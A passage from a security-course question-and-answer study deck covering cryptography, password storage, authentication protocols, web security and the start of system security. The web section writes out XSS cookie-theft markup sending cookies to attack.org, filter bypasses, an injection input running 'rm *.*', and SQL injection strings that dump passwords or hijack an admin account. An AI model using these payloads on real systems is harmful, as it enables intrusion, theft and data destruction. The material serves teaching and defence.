**A80:** With static encryption key pairs, one leaked long-term key retroactively decrypts all recorded sessions. Forward secrecy prevents this by deriving session keys via DHKE.

**Q81:** How do quantum computers affect cryptography?
**A81:** Shor's algorithm breaks factoring and discrete logarithms, so RSA, DHKE and El Gamal all fall. Symmetric crypto survives: Grover's algorithm only halves the effective key length.

**Q82:** Name examples of post-quantum cryptography.
**A82:** The NIST standards ML-KEM and ML-DSA; browsers already deploy the hybrid X25519 + ML-KEM.

**Q83:** What is the advantage of elliptic curve cryptography (ECC)?
**A83:** Similar security with smaller keys and faster operations. 128-bit level: 256-bit ECC vs. 3072-bit RSA/DH (AES-128). 256-bit level: 512-bit ECC vs. 15360-bit RSA/DH (AES-256).

**Q84:** Compare finite-field crypto and ECC (group, operation, public value, secret).
**A84:** Finite field: numbers in Z*_p, multiplication mod p, public g^x mod p, secret exponent x. ECC: points on y^2 = x^3 + ax + b over F_p, point addition, public x·P, secret scalar x. (ECC details are out of scope.)

**Q85:** Where are ECDH(E) and ECDSA/Ed25519 used?
**A85:** ECDH(E) is DHKE on curves (X25519, P-256): TLS 1.3, Signal, SSH, WireGuard. ECDSA/Ed25519 is El Gamal-style signing: passkeys, certificates, Bitcoin.

### Appendix

**Q86:** What is a chosen-plaintext attack (CPA)?
**A86:** The attacker does not know the key but can have arbitrary plaintexts encrypted (encryption oracle). Goal: recognize known plaintext despite encryption, or learn the key(s).

**Q87:** Why is deterministic encryption problematic under CPA? Give an example.
**A87:** Identical inputs give identical outputs. The attacker encrypts "yes" and "no" and compares the results with the observed ciphertext c.

**Q88:** What is a chosen-ciphertext attack (CCA)?
**A88:** The attacker does not know the key but can have arbitrary ciphertexts decrypted (decryption oracle). Goal: learn something about a ciphertext, or derive the key(s). Example: with the Caesar cipher, one chosen ciphertext and its decryption reveal k as the difference of the letters.

**Q89:** How does El Gamal signing work?
**A89:** Private key e, public key y = g^e mod p. Choose k relatively prime to p-1. a = g^k mod p, b = (m - e·a)·k^-1 mod (p-1). The signature is (a, b).

**Q90:** How is an El Gamal signature verified, and why does it work?
**A90:** Check y^a · a^b mod p = g^m mod p. `[+]` Proof: y^a · a^b = g^(ea) · g^(kb) = g^(ea + m - ea) = g^m (mod p).

---

# 04 Authentication

### Basics & password strength

**Q1:** What is authentication, and which categories of proof exist?
**A1:** Proving an identity. Knowledge (what you know), possession (what you have), biometrics (what you are), and miscellaneous (e.g., location, typing habit).

**Q2:** Give examples for knowledge, possession and biometrics.
**A2:** Knowledge: password, PIN, answers to personal questions. Possession: chip card, token, private key (and certificate), electronic ID. Biometrics: eyes, fingerprint, face, voice.

**Q3:** What are the three main challenges of password authentication?
**A3:** How strong is a password? How can passwords be communicated securely? How can they be stored securely?

**Q4:** Besides security, which other aspects matter for authentication?
**A4:** Usability (hard-to-remember passwords, carrying an object), denial of service (an attacker locks an account with three failed attempts), availability (password recovery).

**Q5:** How do you compute the number of possible passwords and the entropy?
**A5:** Combinations: |A|^L (alphabet size |A|, length L). Entropy: h = log2(|A|^L) = L · log2(|A|) bits.

**Q6:** Compute the entropy of an 8-character random password over A-Z, a-z, 0-9.
**A6:** |A| = 62, so 62^8 ≈ 2.18·10^14 combinations and h = 8 · log2(62) ≈ 48 bits. (6 characters: ~36 bits.)

**Q7:** What does the BSI recommend for passwords?
**A7:** Either short and complex (8-12 characters, four character types) or long and less complex (25+ characters, two character types). Avoid family names, simple repetitions and dictionary words.

### Storing passwords

**Q8:** Why must passwords not be stored in plaintext?
**A8:** Password databases leak, e.g., via SQL injection, insiders or service compromises. The attacker then has all passwords immediately.

**Q9:** What happened in the rockyou hack (2009)?
**A9:** 32 million passwords stored in plaintext were stolen via SQL injection and published. The most popular password was "123456".

**Q10:** What went wrong in the Adobe password leak (2013)?
**A10:** 153 million passwords were encrypted with 3DES in ECB mode, so identical 8-byte chunks gave identical ciphertexts and patterns remained visible. Password hints eased guessing, and whoever gets the key can decrypt everything.

**Q11:** Quiz: is encrypting passwords with a secret key a good way to store them?
**A11:** No, there are better ways. Whoever obtains the key (e.g., by compromising the server) can decrypt all passwords.

**Q12:** How does password hashing work?
**A12:** Store H(password) with a preimage-resistant hash. At login, hash the entered password and compare. The system never stores the password, and it can only be found by guessing.

**Q13:** What is a dictionary attack?
**A13:** The attacker tries a list of common passwords. H(word) can be pre-computed once and offline for every word; once the password file is obtained, cracking unsalted hashes is instantaneous.

**Q14:** Why do dictionary attacks work so well?
**A14:** Users choose non-random passwords: about 1 million common passwords versus about 6 quadrillion possible 8-character passwords (94 characters).

**Q15:** At 10 guesses per second, compare a dictionary attack (1,000,000 entries) with an exhaustive search for a random 6-character password (94 characters).
**A15:** Dictionary: at most 100,000 s ≈ 28 h, 14 h on average. Exhaustive search: 94^6 ≈ 6.9·10^11 combinations, about 1,093 years on average.

**Q16:** How fast can a GPU crack SHA-1 hashes, and which tools exist?
**A16:** A commodity GPU tests about 50 billion (5·10^10) SHA-1 hashes per second. Tools: hashcat, John the Ripper.

**Q17:** What is the purpose of password strength checkers?
**A17:** They guide users to better passwords and forbid weak ones. However, it is not easy to determine which passwords are "good".

**Q18:** What is a rainbow table?
**A18:** A pre-computed mapping from hashes to passwords. It is a one-time effort that works for all unsalted hashes.

**Q19:** What is salting?
**A19:** A random nonce (128-256 bits) is chosen for every user and appended before hashing: H(password | salt). Hash and salt are both stored in the database.

**Q20:** What is the benefit of salting?
**A20:** The attacker must hash the common passwords separately for each salt. With n salts, cracking all passwords takes n times longer, and rainbow tables become useless.

**Q21:** What is a pepper, and how does it differ from a salt?
**A21:** A pepper is a secret key used when hashing. It is not stored in the password database but only in the server application. A salt is not secret, is random per user, and is stored next to the hash.

**Q22:** Give two formulas for peppering.
**A22:** H(password | salt | pepper) or HMAC(pepper, salted hash).

**Q23:** In which scenario does a pepper help?
**A23:** When only the password database leaks (e.g., via SQL injection) but the application is not compromised. Without the pepper, the hashes cannot be brute-forced.

**Q24:** What is hash stretching, and which tradeoff does it exploit?
**A24:** Hash computation is deliberately slowed down (compute, memory). A legitimate login does not need to be fast, but brute force has to be efficient.

**Q25:** Name functions for hash stretching and their characteristics.
**A25:** bcrypt: variable number of Blowfish-like rounds, easily > 10^6 times slower to crack. scrypt: memory-hard (16 MB vector). Argon2id. PBKDF2: worse, as it requires less RAM.

**Q26:** How should passwords be stored properly?
**A26:** Hash with a salt and stretching, and optionally a pepper. Plain, encrypted or simply hashed storage allows offline attacks.

### Attacks against passwords

**Q27:** Name attacks against weak passwords and a countermeasure.
**A27:** Dictionary attacks, guessing based on personal information, default passwords (admin:admin). Countermeasure: password managers, which create strong passwords per verifier.

**Q28:** Which attacks work even against strong passwords?
**A28:** (Spear-)phishing, credential stuffing and shoulder surfing.

**Q29:** What is phishing, and what are its typical steps?
**A29:** The attacker impersonates a legitimate partner to steal personal information. (1) Send a legitimate-looking message. (2) Lure the victim to a malicious URL (sparkässe.de). (3) Host a look-alike site and store the credentials. (4) Redirect to the original site to avoid suspicion.

**Q30:** What is spearphishing?
**A30:** Phishing that targets individual persons (e.g., politicians) and uses personal information to blend in, e.g., a forged expected sender.

**Q31:** What is credential stuffing?
**A31:** The attacker takes leaked username/password combinations (phishing, database leaks, darknet) and tests them across many services. It succeeds if the victim reused the credentials.

**Q32:** What is shoulder surfing?
**A32:** Spying on the victim while they enter the password, e.g., on a train, at an ATM or via camera.

### Password-based authentication protocols

**Q33:** What are claimant and verifier?
**A33:** The claimant claims an identity (Alice); the verifier has to verify it (server).

**Q34:** Quiz: is sending (Alice, h(pw)) over an insecure channel secure?
**A34:** No, even without a dictionary! `[+]` An eavesdropper can simply replay h(pw), which acts like the password itself. An offline dictionary attack is possible as well.

**Q35:** How does a challenge-response protocol such as CRAM-SHA1 work?
**A35:** Alice sends her name, the server sends a nonce n, and Alice answers with HMAC-SHA1(pw, n). The password itself is never transmitted. Similar: CHAP, CRAM-MD5.

**Q36:** What is the weakness of CRAM-SHA1?
**A36:** It is prone to offline dictionary attacks: `[+]` an eavesdropper knows n and the response and can test passwords offline. It also needs adjustments to support salting.

**Q37:** Why is password authentication easier over a secure channel?
**A37:** With HTTPS/TLS the channel is set up before the password is sent: traffic has confidentiality and integrity, and the server is authenticated. The raw password can then be transmitted.

### Single sign-on: Kerberos

**Q38:** What is Kerberos, and where is it used?
**A38:** A single sign-on solution: users authenticate once (e.g., per day) and access any number of services without re-entering their secret. Default for Active Directory since Windows 2000.

**Q39:** Describe the three steps of Kerberos.
**A39:** (1) The client authenticates with the Authentication Service (AS) and gets a Ticket Granting Ticket (TGT). (2) It sends the TGT to the Ticket Granting Service (TGS) and gets a Service Ticket (ST). (3) It sends the ST to the server and accesses the service.

**Q40:** What is the Key Distribution Center (KDC) in Kerberos?
**A40:** The component consisting of the Authentication Service (AS) and the Ticket Granting Service (TGS).

### Biometrics

**Q41:** Name the advantages and disadvantages of biometrics.
**A41:** Advantage: cannot easily be forgotten or lost. Disadvantages: cost, installation and maintenance; unreliable comparison algorithms; privacy; possibly forgeable, and then not revocable.

**Q42:** False positive vs. false negative in biometrics?
**A42:** False positive: an unauthorized person gets access. False negative: an authorized person is denied access.

**Q43:** How can fingerprints be cloned voluntarily?
**A43:** Press the finger into a soft material (plastic, wax) and let it harden, then fill this mold with gelatin ("gummy finger") or silicone and let it harden.

**Q44:** How can a fingerprint be cloned without the victim's cooperation?
**A44:** Lift a print from a smooth surface (e.g., glass) with graphite and tape, scan it at high resolution, etch it onto PCB material, and use the PCB as a mold for a gummy. Real example: the CCC published the fingerprint of minister Wolfgang Schäuble in 2008.

### Tokens

**Q45:** What is the general idea of authentication tokens? Name pros and cons.
**A45:** Token and server share a key and generate one-time passcodes. Pros: no password to remember; a captured code is useless once used or expired; can be implemented in smartphones. Cons: risk of loss, must be carried, relatively expensive.

**Q46:** What are the adversarial model and security goal of one-time passcodes?
**A46:** A passive (eavesdropping) adversary. Even after learning passcodes P_1 ... P_n, they must not be able to guess P_(n+1), ideally no better than at random.

**Q47:** How does a time-based token work?
**A47:** Token and server share K and compute P_T = F(K, T). Synchronization is implicit via the clock T.

**Q48:** How does a counter-based token work?
**A48:** Token and server share K and compute P_C = F(K, C). Synchronization is explicit: both increment the counter C after each authentication.

**Q49:** Which synchronization problem do counter-based tokens have?
**A49:** If Alice pushes the button without authenticating, her counter increases but the server's does not (it only increments after a successful login). The counters are out of sync and login fails.

**Q50:** How does an acceptance window solve the problem, and what is its drawback?
**A50:** The server accepts s+1 counters (n, n+1, ..., n+s), which works unless Alice skips more than s codes. Drawback: an attacker's guess is more likely to be correct. Optional fix: require several correct codes in a row.

### Two-factor authentication (2FA)

**Q51:** What is 2FA?
**A51:** Combining two factors from different proof categories, typically "what you know" and "what you have". Examples: bank card + PIN at an ATM, password + code on the phone.

**Q52:** Name options for the second factor.
**A52:** One-time passwords (authentication token, SMS, authenticator app) and U2F. Also email magic links and push notifications.

**Q53:** What are the weaknesses of SMS-based OTPs?
**A53:** They rely on the security of the phone network and the diligence of the providers (SIM swapping), and they are vulnerable to phishing, since the OTP is typed into the website.

**Q54:** What is SIM swapping?
**A54:** The attacker uses the victim's personal information to order a replica of the SIM card from the provider and then receives the victim's SMS OTPs.

**Q55:** Name the pros and cons of authenticator apps (soft tokens).
**A55:** Pros: no dedicated hardware, no SIM swapping, good balance of usability and security. Cons: not strictly 2FA, as both factors may leak if the phone is compromised; phishing for password and OTP is still possible.

### FIDO, U2F & passkeys

**Q56:** Name the pros and cons of passwords.
**A56:** Pros: de-facto standard, everyone knows them, easy to deploy, can be shared with trusted people. Cons: users choose weak ones, attackers can learn them, and a leaked password can be reused indefinitely.

**Q57:** What is the FIDO Alliance, and what are its major contributions?
**A57:** An open industry association that aims to reduce the reliance on passwords. Contributions: U2F as a secure second factor, and its extension to passwordless authentication (passkeys).

**Q58:** What is the high-level idea of FIDO authentication?
**A58:** Challenge-response with public-key crypto: the server sends a nonce, the user answers with sign_Kpriv(nonce), and the server verifies it with K_pub. The secret key is never revealed.

**Q59:** Platform vs. roaming authenticators?
**A59:** Platform: built into the device (e.g., Trusted Platform Module). Roaming: connected via USB/NFC/Bluetooth (e.g., security key or phone).

**Q60:** Name the three parties in U2F/FIDO and the protocols between them.
**A60:** Authenticator (creates and stores keys) ↔ client (browser or OS) via CTAP (CTAP1/CTAP2). Client ↔ relying party (the service) via WebAuthn.

**Q61:** Describe U2F registration.
**A61:** (1) The relying party sends app ID and challenge. (2) The client checks the app ID and forwards it with challenge and origin to the device. (3) The device generates k_pub, k_priv and a key handle h, and returns k_pub, h, an attestation certificate and a signature. (4) The relying party stores k_pub with h for the user.

**Q62:** Why does a U2F device create a new key for every registration and origin?
**A62:** So that users cannot be tracked across websites by their device.

**Q63:** What is key attestation in U2F good for?
**A63:** The relying party can verify properties of the device, e.g., require secure hardware and reject software-only authenticators.

**Q64:** Describe U2F authentication.
**A64:** (1) The server sends nonce N and key handle h. (2) The client sends N, h and the origin to the authenticator. (3) The authenticator checks that the key is valid for the origin and signs N (plus metadata). (4) The client forwards the signature and the server verifies it.

**Q65:** Why does U2F protect against phishing while passwords do not?
**A65:** With passwords, the user has to check the origin. With U2F, the browser passes on the real origin; for a look-alike domain the authenticator finds no key and signs nothing.

**Q66:** Which problems does U2F address?
**A66:** Password database leaks, phishing and credential stuffing (no shared secret), person-in-the-middle attacks (origin check, unless same origin or broken TLS PKI/DNS), and password theft (mitigated via 2FA).

**Q67:** Which problems does U2F not address?
**A67:** Lost, forgotten or broken authenticators; cost (25-100 €); malware on the client (e.g., tricking the user into approving, stealing cookies or tokens); website vulnerabilities that leak cookies or tokens.

**Q68:** How do passkeys differ from U2F credentials?
**A68:** U2F credentials are bound to one hardware authenticator that must be carried. Passkeys are passwordless credentials without dedicated hardware: stored on devices or in password managers, and optionally synced via the cloud.

**Q69:** Name the advantages of passkeys.
**A69:** Phishing resistant, no weak or reused passwords, user-friendly, usable on multiple devices; hardware-backed passkeys are stored securely in a TPM/TEE.

**Q70:** Name the disadvantages of passkeys.
**A70:** Device dependency (login on another device, e.g., via QR code), reliance on cloud sync, not supported by all websites, ecosystem dependence (Microsoft vs. Apple), non-trivial backups.

### Appendix

**Q71:** Which functions F are used in authentication tokens in practice?
**A71:** F(K,C) = H(C|K): old RSA SecurID, with the proprietary ASHF. F(K,C) = AES_K(C): RSA SecurID today (simplified). F(K,T) = HMAC(K,T): TOTP (RFC 6238), e.g., Google Authenticator.

**Q72:** What was the problem with the old RSA SecurID hash (ASHF)?
**A72:** The proprietary hash was weak: with two months of passcodes, the 64-bit key of 10% of the tokens could be recovered. `[+]` A good example for Kerckhoffs's principle.

---

# 05 Web Security

### Overview

**Q1:** How is the code of a web application split between client and server?
**A1:** Client (browser): HTML, CSS, JavaScript, WebAssembly. Server: PHP, Ruby, Python, Java, Perl, ASP, etc.

**Q2:** Why are web applications often insecure?
**A2:** Security is rarely the developers' main concern. Results: poorly written scripts with inadequate input validation and insufficient protection of sensitive data.

**Q3:** Name the three most prevalent web vulnerability categories with one sentence each.
**A3:** CSRF: a bad website tricks the browser into reusing existing cookies for unintended requests. XSS: malicious code is injected into a trusted website and executed by the user's browser. SQLi: malicious data sent to a website is interpreted as code in a database query.

### HTTP, URL & JavaScript

**Q4:** What does it mean that HTTP is stateless?
**A4:** A single request gets a single response. There is no inherent notion of authentication or sessions.

**Q5:** Compare HTTP/1, HTTP/2 and HTTP/3.
**A5:** HTTP/1: human-readable ASCII plain text, over TCP. HTTP/2: machine-readable and optimized (multiplexing), over TCP; browsers mandate TLS. HTTP/3: uses QUIC as transport protocol, with TLS.

**Q6:** What are the components of an HTTP/1 request?
**A6:** Request line (method, path, protocol: `GET /index.html HTTP/1.1`), headers (`header: value`), an empty line (CRLF) that ends the headers, and an optional body (e.g., for POST).

**Q7:** What are the components of an HTTP/1 response?
**A7:** Status line (protocol, status code, status text: `HTTP/1.0 200 OK`), headers, an empty line, and the response body.

**Q8:** What is GET used for, and what should it not do?
**A8:** It retrieves a resource. It should not cause side effects on the server's state ("safe method", RFC 9110) and should not carry a message body.

**Q9:** How are GET parameters passed, and why is that a problem for sensitive data?
**A9:** Via the URL: `/site.cgi?name=value&name2=value2`. URLs end up in log files and in the Referer header.

**Q10:** What is POST used for, and how can its body be encoded?
**A10:** Sending data to the server for storage or processing; it should be used for state-changing operations. Body: URL-encoded, JSON-encoded, or multipart form-data.

**Q11:** Name the parts of the URL `http://foo:bar@example.org:80/path/to/doc.html?p1=v1&p2=v2#top`.
**A11:** Protocol `http`, user/pass `foo:bar`, hostname `example.org`, port `80`, path `/path/to/doc.html`, query `p1=v1&p2=v2`, fragment `top`.

**Q12:** What is JavaScript, and what can it do in a web page?
**A12:** An imperative, dynamically typed, object-oriented, interpreted (or JIT-compiled) script language. It is served by the server and executed on the client, can read and modify the DOM (Document Object Model), and is triggered by events (load, click, submit, etc.).

**Q13:** Why is client-side input validation with JavaScript not a security measure?
**A13:** Any client-side code can be disabled and circumvented by the client. `[+]` Input must therefore always be validated on the server as well.

### Cookies & sessions

**Q14:** Describe the five steps of form-based web authentication with sessions.
**A14:** (1) Client visits the login page. (2) Server serves the login form. (3) User sends credentials. (4) Server validates them, then creates, stores and returns a secret cookie. (5) Subsequent requests include the cookie, and the server looks it up in its database.

**Q15:** What is a cookie, and what is it good for?
**A15:** A server-generated store that the client sends with every request matching the cookie's scope (domain, optionally path). It brings state to HTTP and thus enables sessions.

**Q16:** What do the cookie attributes Expires, Domain and Path do?
**A16:** Expires: when the cookie should be deleted. Domain: for which domain it is valid. Path: only send it for this path and its sub-paths.

**Q17:** What is a host-only cookie, and what happens if Domain is set to a parent domain?
**A17:** Host-only (default, no Domain attribute): valid only for the exact current host. With `Domain=tu-dortmund.de` set on sfl.cs.tu-dortmund.de, the cookie is valid for `*.tu-dortmund.de`, i.e., all subdomains.

**Q18:** What do the cookie attributes HttpOnly and Secure do?
**A18:** HttpOnly: no access from JavaScript via `document.cookie`. Secure: only transmitted over HTTPS.

**Q19:** Explain SameSite=Strict, Lax and None.
**A19:** Strict: never sent on cross-site requests. Lax: cross-site only on top-level navigations with safe methods (e.g., clicking a link). None: always sent (requires Secure).

### Same-Origin Policy

**Q20:** What is the Same-Origin Policy (SOP)?
**A20:** A browser policy that limits scripts: they cannot access sub-documents (iframes, popups) or read resources of a foreign origin.

**Q21:** When do two documents have the same origin?
**A21:** When the triple (protocol, host, port) matches exactly.

**Q22:** Can a script on ls4-www.cs.tu-dortmund.de read cookies from an iframe showing sfl.cs.tu-dortmund.de?
**A22:** No, access denied: the hosts differ, so the origins differ, even though both belong to tu-dortmund.de.

**Q23:** How can the SOP be relaxed?
**A23:** Via Cross-Origin Resource Sharing (CORS): the server allows other origins with the `Access-Control-Allow-Origin` header.

**Q24:** Against which attacks does the SOP not help on its own?
**A24:** XSS, because the injected code runs in the origin of the vulnerable site; and CSRF, because it does not read cookies but reuses them.

### Cross-Site Request Forgery (CSRF)

**Q25:** What is CSRF?
**A25:** An attack that forces a user to execute unwanted actions on a web application in which they are currently authenticated.

**Q26:** What are the three assumptions of a CSRF attack?
**A26:** The user is logged in to the target service; the attacker can trigger arbitrary requests at the user (e.g., via iframe or JavaScript); the attacker can predict the request parameters.

**Q27:** Describe a CSRF attack on bank.com.
**A27:** (1) The user logs in to bank.com; the session cookie is in the browser. (2) The user visits a malicious site with a pre-filled form for `bank.com/do_transfer`, which a script submits automatically. (3) The browser attaches the bank cookie and the transfer is executed.

**Q28:** What is the root cause of CSRF?
**A28:** The browser automatically attaches cookies to requests, even when another site triggers them. Cookie authentication on its own is thus insufficient.

**Q29:** How does an anti-CSRF token work?
**A29:** The server includes a random per-user token in all forms as a hidden field and processes a request only if a valid token was submitted. The attacker cannot predict the token.

**Q30:** How should anti-CSRF tokens not be generated, and why?
**A30:** Hash of the user ID: the attacker can forge it. Session ID: it would become part of the DOM and could leak via URL, referrer or logs.

**Q31:** Name two ways to bind an anti-CSRF token to the session.
**A31:** A state table on the server that maps session ID to token, or a keyed HMAC of the session ID (no extra state required).

**Q32:** Quiz: why can't an attacker simply read the anti-CSRF token?
**A32:** Because of the SOP: `[+]` the attacker's site can trigger requests to the target, but its scripts cannot read the target's page containing the token.

**Q33:** Why is "site" not the same as "origin"? Give an example.
**A33:** Site = scheme + registrable domain (tu-dortmund.de). Origin = protocol, host, port. ls4-www.cs.tu-dortmund.de and sfl.cs.tu-dortmund.de are cross-origin but same-site, so SameSite cookies do not help between them.

**Q34:** How does Origin header validation defend against CSRF?
**A34:** Browsers add `Origin` to cross-origin requests and to all non-GET/HEAD requests, and scripts cannot forge it. The server rejects state-changing requests from unknown origins (403).

**Q35:** List all CSRF defenses from the lecture.
**A35:** Anti-CSRF tokens, SameSite cookies, Origin header validation. Also mentioned, but not discussed: double-submit cookies.

### Cross-Site Scripting (XSS)

**Q36:** What does the server side of a web application do?
**A36:** It accepts and processes input from remote users, usually interacts with back-end databases, and returns dynamically generated HTML with content from many sources.

**Q37:** How does PHP access form data?
**A37:** Via global arrays such as `$_GET` and `$_POST`, e.g., `$_GET["firstname"]`.

**Q38:** What is XSS?
**A38:** A type of injection in which malicious scripts are injected into otherwise benign and trusted websites. Data becomes code in the victim's browser.

**Q39:** What is reflected XSS, and what are its assumptions?
**A39:** The attack script is immediately reflected back to the user as part of the vulnerable site's response. Assumptions: the user follows an attacker-controlled URL, and the URL contains malicious data that is included in the response.

**Q40:** What is stored XSS, and what are its assumptions?
**A40:** The malicious code is stored in the web application (e.g., in the database) and displayed later. Assumptions: the attacker can store unsafe HTML in the backend, and the user visits a page that renders it.

**Q41:** Compare reflected and stored XSS.
**A41:** Reflected: immediate; each victim must open a malicious URL. Stored: persistent; the victim only visits the normal page, and usually several users are hit (e.g., a forum post).

**Q42:** Why is this code vulnerable? `echo("Welcome, " . $_GET['user'] . "!");`
**A42:** User input is written to the page without encoding. `?user=Maria<script>alert("xss");</script>` makes the browser execute the script.

**Q43:** How can an attacker steal cookies with XSS?
**A43:** The injected script reads `document.cookie` and sends it to the attacker, e.g., by writing an image tag: `<img src='https://attack.org/steal.php?c=...'>`.

**Q44:** Why does XSS bypass the SOP?
**A44:** The injected code runs in the same origin as the vulnerable website.

**Q45:** Where can JavaScript hide besides `<script>` tags?
**A45:** In URIs with the javascript scheme: `<iframe src="javascript:...">`. In event handler attributes (OnSubmit, OnError, OnLoad): `<img src="none" OnError="alert(document.cookie)">`.

### Defenses against XSS

**Q46:** How do safe libraries/APIs prevent XSS in client-side code?
**A46:** Unsafe sinks have safe counterparts. Unsafe: `document.write("<p>" + location.href + "</p>")`. Safe: create the element and set `p.innerText`, so the content is treated as text.

**Q47:** How can client-side XSS be detected?
**A47:** Tainting: follow user-provided data and see when it is used as code. Or search for known XSS patterns (e.g., browser plugins).

**Q48:** What is output encoding? Give a PHP example.
**A48:** Special characters of untrusted input are converted so that the browser shows them as text. `htmlentities("<script>")` becomes `&lt;script&gt;`.

**Q49:** What is the difference between `htmlentities()` and `strip_tags()`?
**A49:** `htmlentities()` converts applicable characters to HTML entities (the tag is displayed as text). `strip_tags()` removes all HTML/PHP tags: `<script>alert('attack');</script>` becomes `alert('attack');`.

**Q50:** A filter removes `<script` once. How can it be bypassed?
**A50:** With `<scr<scriptipt src="...">`: after removing the inner `<script`, the remaining parts form `<script src="...">`. The filter itself creates the attack, so it would have to be reapplied until nothing is found.

**Q51:** A filter blocks `java&#x09;script`. How can it be bypassed?
**A51:** With `java&#x26;#x09;script`: `&#x26;` decodes to `&`, so the filter turns it into `java&#x09;script`, the blocked input (`&#x09;` is a horizontal tab).

**Q52:** What does OWASP recommend for input validation?
**A52:** A "positive" security policy (allowlist): validate headers, cookies, query strings, form and hidden fields against a rigorous specification of what is allowed. "Negative" (signature-based) policies are hard to maintain and likely incomplete.

**Q53:** What do HttpOnly cookies protect against, and which XSS attacks remain possible?
**A53:** They prevent cookie theft via XSS. Still possible: setting cookies (session fixation), attacks on browser password managers (UI redressing, reading auto-filled fields), and XSS-based CSRF.

**Q54:** What is a session fixation attack?
**A54:** The attacker tricks the victim's client into sharing a session with the attacker, e.g., by setting a cookie via XSS.

**Q55:** Why does XSS-based CSRF work even if CSRF defenses are in place?
**A55:** `[+]` The script runs in the target's own origin: it can read the anti-CSRF token, and its requests are same-origin and same-site.

**Q56:** What is the Content Security Policy (CSP)?
**A56:** The server specifies (via HTTP header or `<meta>`) which content may be loaded from where. It mitigates XSS and disables inline scripts and style attributes by default.

**Q57:** What do these CSPs mean: `script-src 'self'` and `img-src 'self' img.com`?
**A57:** The first allows only JavaScript in files loaded from the same origin. The second allows only images from the same origin and img.com.

**Q58:** Quiz: how do you fix `echo("Hi " . $_GET['user'] . "!");`?
**A58:** Encode the output: `echo "Hi " . htmlspecialchars($_GET['user'], ENT_QUOTES, 'UTF-8') . "!";`. `[+]` A CSP is only an additional layer that mitigates the impact, and disabling JavaScript at the client is not a fix by the website.

### Code & SQL injection

**Q59:** What is code injection?
**A59:** A user can force the web application to execute user-controlled code due to unsanitized inputs.

**Q60:** How can `eval('echo ' . $v . ' * ' . $v . ';');` be exploited if `$v = $_GET['number']`?
**A60:** With `number=5; system("rm *.*"); //` the server executes `echo 5; system("rm *.*");`. The `//` comments out the rest.

**Q61:** Write SQL statements to fetch, add and modify data.
**A61:** `SELECT * FROM people WHERE name='Peter';` `INSERT INTO people (name, passwd) VALUES ('Dumb', '12345');` `UPDATE people SET passwd='cut3_Cat' WHERE name='Dumb';`

**Q62:** What is SQL injection (SQLi)?
**A62:** An input validation vulnerability at the interface between web app and database: untrusted input is used in an SQL query without sanitization, so data is interpreted as a command and alters the intended query.

**Q63:** How does an attacker read all orders if the query ends with `WHERE userid=` + input?
**A63:** With the input `4123 OR 1=1`: the WHERE condition is always true, so the query returns the private data of all users.

**Q64:** What can an attacker do if multiple queries separated by `;` are allowed?
**A64:** Execute arbitrary statements. Create a user: `0; INSERT INTO people ... ; --`. Hijack the admin account via password reset: `0; UPDATE people SET email='hacker@root.org' WHERE uname='admin'; --`.

**Q65:** What is the `--` at the end of an SQL injection good for?
**A65:** `[+]` It starts an SQL comment, so the rest of the original query is ignored.

**Q66:** What is UNION-based SQLi, and what does it require?
**A66:** A second query is appended and its results appear in the page. Number and types of columns must match the original query. Table and column names can be found via `information_schema`.

**Q67:** The original query selects 4 columns. How do you read names and passwords via UNION?
**A67:** `userid=0 UNION SELECT name, passwd, NULL, NULL FROM people`. The two NULLs fill up the four columns. The page then lists usernames and passwords as "pizzas" and "toppings".

**Q68:** What is blind SQLi, and which two variants exist?
**A68:** The page shows neither query results nor errors, but its behavior differs. Boolean-based: normal content is shown if the injected condition is true. Time-based: the response is slow if the condition is true.

**Q69:** Explain `AND ASCII(SUBSTRING((SELECT passwd FROM people WHERE name='admin'), 1, 1)) > 109`.
**A69:** The inner SELECT returns the admin's password, SUBSTRING takes its first character, and ASCII converts it to its code, which is compared to 109 ("m"). True: normal list. False: empty list.

**Q70:** The admin's password starts with "c" (ASCII 99). What does the page show for the condition `> 109`?
**A70:** 99 > 109 is false, so the list is empty. The attacker learns that the character code is at most 109.

**Q71:** How does time-based blind SQLi work in MySQL?
**A71:** With `IF(condition, SLEEP(3), 0)`: if the condition is true, the response is delayed by 3 seconds; otherwise it returns immediately. The list is empty in both cases.

**Q72:** How many requests does blind SQLi need per character, and why?
**A72:** About 7, using binary search: `[+]` 2^7 = 128 ASCII characters. Tools like sqlmap automate this.

### Defense: prepared statements

**Q73:** What are prepared statements and bind variables?
**A73:** Bind variables are query placeholders that are guaranteed to be data, not code. Prepared statements are static queries with bind variables; their structure is always independent of the actual inputs.

**Q74:** Write a prepared statement in PHP for `WHERE userid = ...`.
**A74:** `$stmt = $db->prepare("SELECT ... FROM orders WHERE userid = :userid");` then `$stmt->execute(['userid' => $_GET["userid"]]);`

**Q75:** How do you bind a variable to a type in PHP?
**A75:** With bindValue: `$stmt->bindValue(':userid', $_GET["userid"], PDO::PARAM_INT); $stmt->execute();`

**Q76:** Why should SQL inputs not be sanitized manually?
**A76:** It is too prone to errors. Prepared statements separate data and code reliably.

**Q77:** Match the main mitigations: SQLi, XSS, CSRF.
**A77:** SQLi: prepared statements. XSS: input validation/output encoding, HttpOnly cookies, CSP. CSRF: anti-CSRF tokens (or double-submit cookies).

### Appendix: clickjacking

**Q78:** What is clickjacking (UI redressing)?
**A78:** The attacker embeds the target site in an invisible iframe (`opacity:0`) on top of a decoy button. The user's click lands on the target site, with the victim's cookies and session.

**Q79:** Why do anti-CSRF tokens not help against clickjacking?
**A79:** The user submits the real form of the target site, which contains the valid token.

**Q80:** How can a website prevent clickjacking?
**A80:** Forbid framing with `Content-Security-Policy: frame-ancestors 'none'` (or `'self'`), sent as an HTTP header, not in `<meta>`. Legacy: `X-Frame-Options: DENY / SAMEORIGIN`. SameSite=Lax/Strict also helps: the cookies are not sent into cross-site iframes.

**Q81:** Why is JavaScript "frame busting" unreliable?
**A81:** The attacker can, for example, use a sandboxed iframe, which disables scripts.

---

# 06 System Security

### Overview

**Q1:** What is a "system" in system security?
**A1:** A set of hardware resources (CPU, memory, storage, peripherals), managed by the operating system (OS) and made available to user processes through well-defined interfaces and abstractions.

**Q2:** What is the role of the OS?
**A2:** It is an intermediary that ensures secure, efficient and fair access to the hardware, so that multiple programs can run concurrently without interfering with one another.

**Q3:** How can a malicious process end up on a system?
**A3:** A malicious user, a vulnerable application that was taken over, a malicious browser plugin or extension, or malware.

**Q4:** Which three mechanisms restrict a malicious process, and what does each prevent?
**A4:** Execution privileges: executing arbitrary instructions. Virtual memory: accessing arbitrary memory. Resource permissions: accessing resources of others (e.g., files).

**Q5:** How do the security mechanisms work together when a process reads a file?
